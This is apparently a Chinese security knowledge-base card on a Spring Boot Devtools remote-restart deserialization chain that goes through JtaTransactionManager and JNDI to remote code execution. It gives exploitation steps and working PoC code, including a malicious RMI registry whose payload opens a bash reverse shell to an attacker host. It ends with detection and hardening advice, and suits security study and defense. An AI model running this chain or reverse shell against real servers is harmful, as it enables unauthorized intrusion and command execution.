---
id: web-java-framework-spring-boot-devtools-remote-restart-deserialization-jndi
title: Spring Boot Devtools 远程重启接口反序列化：X-AUTH-TOKEN 弱/泄露 secret 后 POST 序列化对象，经 JtaTransactionManager readObject 触发 JNDI（BeanFactory + ELProcessor）RCE
type: scenario
domain: web
path: web/java/framework/spring
technique: spring-boot-devtools-remote-restart-jta-jndi-rce
tags:
- java
- spring-boot
- devtools
- deserialization
- jndi
- rmi
- jta
- spring-tx
- beanfactory
- elprocessor
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V980
  verified_at: '2026-11-20T23:36:32+08:00'
  notes: 已对照原文全文与6张图片核对：Devtools /restart 路径、X-AUTH-TOKEN与spring.devtools.remote.secret鉴权、HttpRestartServer.readObject（强转在readObject之后）、spring-tx JtaTransactionManager.setUserTransactionName触发JNDI、RMI ResourceRef+BeanFactory+ELProcessor+forceString KINGX=eval、JDK 8u265对远程codebase禁用的本地工厂绕过、反弹shell执行./catforflag取flag（图06）均与原文一致；卡内无sources/URL/文章ID；wiki链接均存在；与Actuator restart-logging、ufida JNDI、weblogic JtaTransactionManager等卡入口不同，dedup related 成立。原文仅给复现环境JDK 8u265/spring-tx 5.2.8/tomcat-embed-core 9.0.37，未写影响版本区间，未设affected_versions。未验证点：未搭建环境复跑。
url: /docs/web/java/framework/spring/web-java-framework-spring-boot-devtools-remote-restart-deserialization-jndi/
draft: false
kb_aliases:
- spring-boot-devtools 反序列化
- Devtools remote restart 反序列化
- HttpRestartServer readObject
- X-AUTH-TOKEN secret
- spring.devtools.remote.secret
- JtaTransactionManager JNDI
- BeanFactory ELProcessor
- /.~~spring-boot!~/restart
---

## 一句话结论

`spring-boot-devtools` 的远程重启服务（RemoteServerApplication）暴露 `POST /.~~spring-boot!~/restart`，`HttpRestartServer.handle()` 会对请求体直接 `new ObjectInputStream(request.getBody()).readObject()`，仅用 HTTP 头 `X-AUTH-TOKEN` 与配置项 `spring.devtools.remote.secret` 比对来鉴权；当 secret 为弱/默认值或被泄露时，攻击者可提交任意序列化对象，用 spring-tx 的 `org.springframework.transaction.jta.JtaTransactionManager`（其 `readObject` 会回调 `afterPropertiesSet()` 触发 `userTransactionName` 的 JNDI lookup）连接恶意 RMI/LDAP，再用本地 Tomcat `BeanFactory` + `javax.el.ELProcessor` 绕过 JDK 8u265 等高版本限制执行命令。

## 原理

- **Devtools 暴露的不只是热部署**：`spring-boot-devtools` 为支持远程调试/热重启提供 RemoteServerApplication，HTTP 接口路径为 `/.~~spring-boot!~/restart`。`HttpRestartServerHandler.handle()` 转调 `HttpRestartServer.handle()`：确认 `Content-Length > 0` 后把请求体包进 `ObjectInputStream` 并 `readObject()`，再强转 `ClassLoaderFiles` 调用 `updateAndRestart()`。**强转发生在 readObject 之后**，所以即使对象不是 `ClassLoaderFiles`，反序列化副作用已经发生——这是一个标准的原生反序列化入口。
- **鉴权是共享 secret，不是会话**：请求需带 `X-AUTH-TOKEN` 头，值与 `spring.devtools.remote.secret` 配置一致才放行。该 secret 由开发者在 `application.properties` 中设置（常见写法 `spring.devtools.remote.secret=${SECRET}`），Spring 官方文档也提示"任何能拦截流量的人都能拿到 secret（且通常很好猜）"；弱值、示例值、环境变量/配置泄露都会让该接口变成任意反序列化入口。
- **JtaTransactionManager 为什么会在反序列化时 lookup**：`org.springframework.transaction.jta.JtaTransactionManager` 自定义了 `readObject`，在 `defaultReadObject()` 之后调用 `afterPropertiesSet()`；后者初始化事务管理器时对 `userTransactionName` 调用 `JndiTemplate.lookup(...)`。因此只要序列化时把 `userTransactionName` 设为 `rmi://attacker:1099/Object`（或 `ldap://`），目标在 `readObject` 阶段就会发起 JNDI 请求，无需业务方法调用。
- **高版本 JDK 的 JNDI 依然是本地工厂链**：JDK 8u265 默认 `trustURLCodebase=false`，远程 codebase 加载被禁；但 JNDI 客户端会优先在本地 classpath 查找 `Reference` 指定的 `ObjectFactory`。目标引入 `tomcat-embed-core 9.0.37` 后，`org.apache.naming.factory.BeanFactory` 与 `javax.el.ELProcessor` 均可用：攻击者 RMI Registry 返回 `ResourceRef`（className=`javax.el.ELProcessor`、factoryClassLocation=null、factoryClassName=`org.apache.naming.factory.BeanFactory`、`forceString=KINGX=eval`、`KINGX=<EL 表达式>`），BeanFactory 本地实例化 ELProcessor 并经反射调用 `eval`，EL 里用 `ScriptEngineManager` 取 JavaScript 引擎执行 `ProcessBuilder`，完成命令执行/反弹 shell。
- **为什么整条链成立**：入口只依赖一个可猜测/可泄露的 secret，sink 是无类型限制的 `readObject`，而 spring-tx 的 JtaTransactionManager 把 JNDI lookup 提前到反序列化阶段；JNDI 高版本绕过又只依赖目标本地已有的 Tomcat/EL 类，不需要目标出网加载远程类。三层各自都是公开机制，组合后即从"能访问 devtools 端口"到 RCE。

## 触发条件

- 目标应用引入了 `spring-boot-devtools` 且启用了远程重启服务（设置 `spring.devtools.remote.secret` 并运行 RemoteServerApplication；常见于开发/测试环境暴露到网络，或被打包进生产镜像）。
- devtools 端口（默认独立端口，文章示例 8080/服务器端口）可从攻击者网络访问，`/.~~spring-boot!~/restart` 路由可达。
- `X-AUTH-TOKEN` 对应的 secret 为弱/默认/可猜测值，或已通过 SSRF/配置泄露/流量截获获得（原文即从 SSRF 读 `/proc/self/environ` 拿到 `SECRET`）。
- 目标 classpath 存在可用于反序列化的 gadget：原文为 `spring-tx 5.2.8`（JtaTransactionManager）+ `tomcat-embed-core 9.0.37`（BeanFactory/ELProcessor），JDK 8u265；攻击者 RMI/LDAP 服务可被目标访问。
- 若目标 classpath 另有 CC/其它 gadget，同一入口也可换链，不依赖 spring-tx。

## 利用步骤

1. 探测 devtools 端点：访问 `/.~~spring-boot!~/restart`，结合响应/错误判断 RemoteServerApplication 是否开启；确认 secret 来源（弱值尝试、配置文件泄露、SSRF 读环境变量、流量截获）。
2. 准备恶意 JNDI 服务：在攻击者 VPS 启动 RMI Registry（指定 `java.rmi.server.hostname`），绑定 `ResourceRef`（`javax.el.ELProcessor` + `org.apache.naming.factory.BeanFactory` + `forceString=KINGX=eval` + EL 表达式反弹 shell）。
3. 生成序列化 payload：`new JtaTransactionManager()`，`setUserTransactionName("rmi://attacker:1099/Object")`，`ObjectOutputStream` 写入文件。
4. 发送请求：`POST /.~~spring-boot!~/restart`，`Content-Type: application/octet-stream`，`X-AUTH-TOKEN: <secret>`，请求体为序列化字节；可用 Python/curl 直接发送原始 body。
5. 目标 `readObject` → JtaTransactionManager.afterPropertiesSet → JNDI lookup → 加载本地 BeanFactory → ELProcessor.eval → 反弹 shell/命令执行。
6. 验证：在攻击者监听端收到 shell，执行 `id`、读取目标文件（原文执行 `./catforflag flag` 取 flag）。

## PoC

序列化攻击对象（spring-tx）：

```java
import java.io.*;
import org.springframework.transaction.jta.JtaTransactionManager;

public class Poc {
    public static void main(String[] args) throws Exception {
        JtaTransactionManager obj = new JtaTransactionManager();
        obj.setUserTransactionName("rmi://10.10.0.2:1099/Object");   // 攻击者 RMI
        try (ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("expObject"))) {
            oos.writeObject(obj);
        }
    }
}
```

恶意 RMI Registry（返回本地 BeanFactory 可处理的 ResourceRef）：

```java
import javax.naming.StringRefAddr;
import java.rmi.registry.*;
import com.sun.jndi.rmi.registry.ReferenceWrapper;
import org.apache.naming.ResourceRef;

public class EvilRMI {
    public static void main(String[] args) throws Exception {
        System.setProperty("java.rmi.server.hostname", "10.10.0.2");
        Registry registry = LocateRegistry.createRegistry(1099);
        ResourceRef ref = new ResourceRef("javax.el.ELProcessor", null, "", "",
                true, "org.apache.naming.factory.BeanFactory", null);
        ref.add(new StringRefAddr("forceString", "KINGX=eval"));
        ref.add(new StringRefAddr("KINGX",
            "\"\".getClass().forName(\"javax.script.ScriptEngineManager\").newInstance()" +
            ".getEngineByName(\"JavaScript\")" +
            ".eval(\"new java.lang.ProcessBuilder['(java.lang.String[])'](" +
            "['/bin/bash','-c','/bin/bash -i >& /dev/tcp/attackerip/7890 0>&1']).start()\")"));
        registry.bind("Object", new ReferenceWrapper(ref));
    }
}
```

发送请求：

```http
POST /.~~spring-boot!~/restart HTTP/1.1
Host: target:8080
Content-Type: application/octet-stream
X-AUTH-TOKEN: <spring.devtools.remote.secret>
Content-Length: <len>

<expObject 序列化字节>
```

说明：原文目标 JDK 8u265、依赖 tomcat-embed-core 9.0.37 / spring-tx 5.2.8；未在真实目标复跑。

## 变体与关联

- **同一 sink 的其他 gadget**：devtools 的 `readObject` 不受类型限制，任何 classpath 上可用的原生反序列化链都可用（CommonsCollections、Spring 系列、JDK 链等）；JtaTransactionManager 只是把 JNDI 触发点前移到 readObject 的一种。
- **JNDI 高版本链的细节**见 `[[web-java-deserialization-jndi-high-version-beanfactory-el]]` 与 gadget 选型 `[[web-java-deserialization-jndi-tomcat-beanfactory-gadget-catalog]]`（ELProcessor/GroovyShell/SnakeYAML 等，按目标依赖替换）。
- **secret 获取变体**：弱口令/示例值爆破；配置文件、`/actuator/env`、heapdump 泄露；SSRF 读 `/proc/self/environ`（原文经 `[[web-generic-ssrf-java-url-prefix-protocol-blacklist-bypass-file-read]]` 获取）；中间人截获（官方文档明确提示）。
- **JtaTransactionManager 的其他入口**：Weblogic CVE-2018-3191 等原生反序列化点（见 `[[web-java-component-weblogic-cve-2018-3191-jtatransactionmanager-jndi]]`），本卡区别在入口是 Devtools HTTP 反序列化。
- **边界**：未启用 devtools 远程服务、secret 为强随机且未泄露、或目标 classpath 无 JNDI/本地工厂/gadget 类时链不成立；JNDI 出站被防火墙阻断时需换不出网的 gadget。

## 检测与防御

- **不要在生产启用 devtools 远程功能**：`spring-boot-devtools` 使用 `<optional>true</optional>` 并以 `--no-dev`/多模块方式排除生产制品；禁止 `RemoteServerApplication` 与 `spring.devtools.remote.secret` 出现在生产配置。
- **secret 强度**：如确需使用，设置高熵随机 secret 并定期轮换，不放在环境变量明文（原文即从 environ 泄露）、不写入日志；限制 devtools 端口的来源 IP。
- **入口防护**：网关/WAF 拦截 `/.~~spring-boot!~/restart` 路径与 `X-AUTH-TOKEN` 请求；对 `Content-Type: application/octet-stream` 且 body 以 `aced0005`（Java 序列化魔数）开头的请求告警。
- **JNDI 加固**：`trustURLCodebase=false`（默认）+ 禁用/白名单本地 ObjectFactory（尤其 `org.apache.naming.factory.BeanFactory`）、限制 `javax.el.ELProcessor`/`ScriptEngineManager` 使用；出站禁止 RMI/LDAP 到非受信地址。
- **检测**：Devtools 端口出现 POST + `X-AUTH-TOKEN`；进程发起 RMI/LDAP 连接后拉起 bash/calc；JNDI 响应含 `BeanFactory`/`forceString`/`ELProcessor`；应用日志出现 `Unable to handler restart server HTTP request` 伴随反序列化异常。
